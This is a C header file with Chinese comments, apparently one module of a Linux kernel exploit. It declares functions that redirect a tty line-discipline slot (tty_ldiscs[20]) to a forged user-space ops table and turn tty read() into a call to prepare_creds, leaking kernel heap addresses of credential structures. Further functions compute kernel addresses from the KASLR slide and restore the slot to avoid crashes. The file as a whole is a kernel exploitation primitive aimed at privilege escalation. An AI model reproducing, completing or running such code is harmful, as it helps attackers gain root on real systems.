/*
 * gl_ldisc.h — ldisc 通道（假 ops 页 → 任意读泄漏）
 *
 * 原理：
 *   把 tty_ldiscs[20] 写成用户态假 ops 页地址 ⇒ TIOCSETD(20) 后，
 *   该 tty 的 read() 走 ops->read，而我们把 ops->read 填成 prepare_creds
 *   ⇒ read() 返回值即新 cred 的内核堆地址低 32 位（线性映射 ⇒ 加基址得完整 VA）。
 *
 * 退出纪律（**任何出口都必须先 restore**）：
 *   TIOCSETD(0) 复原，否则进程 exec/exit 拆 mm 后 tty 拆卸会去写假 ops 的
 *   refcount（页已不在）⇒ oops。v78 首版就栽在这里。
 */
#ifndef GL_LDISC_H
#define GL_LDISC_H

/* 打开 /dev/ptmx 并确保 ldisc 通道就绪（必要时自动安装 tty_ldiscs[20]）。
 * slide: KASLR slide（用于算 tty_ldiscs / prepare_creds 的完整地址）。
 * 返回 tty fd（>=0），失败返回 -1。 */
int gl_ldisc_open(unsigned long slide);

/* 只安装通道（把 tty_ldiscs[20] 指向假 ops 页），不打开新 tty。
 * tty20: tty_ldiscs[20] 的内核地址。返回 1 成功 / 0 失败。 */
int gl_ldisc_install(unsigned long tty20);

/* 泄漏一次：返回 prepare_creds() 新 cred 的堆地址低 32 位（0 表示失败）。 */
unsigned long gl_ldisc_leak(int fd);

/* 复原 ldisc 并关闭 fd（幂等；所有出口都要调）。 */
void gl_ldisc_close(int fd);

/* 计算 tty_ldiscs[GL_DISC_IDX] 的内核地址。 */
unsigned long gl_ldisc_tty_slot(unsigned long slide);

/* 计算 prepare_creds 的内核地址。 */
unsigned long gl_ldisc_prepare_creds(unsigned long slide);

#endif /* GL_LDISC_H */
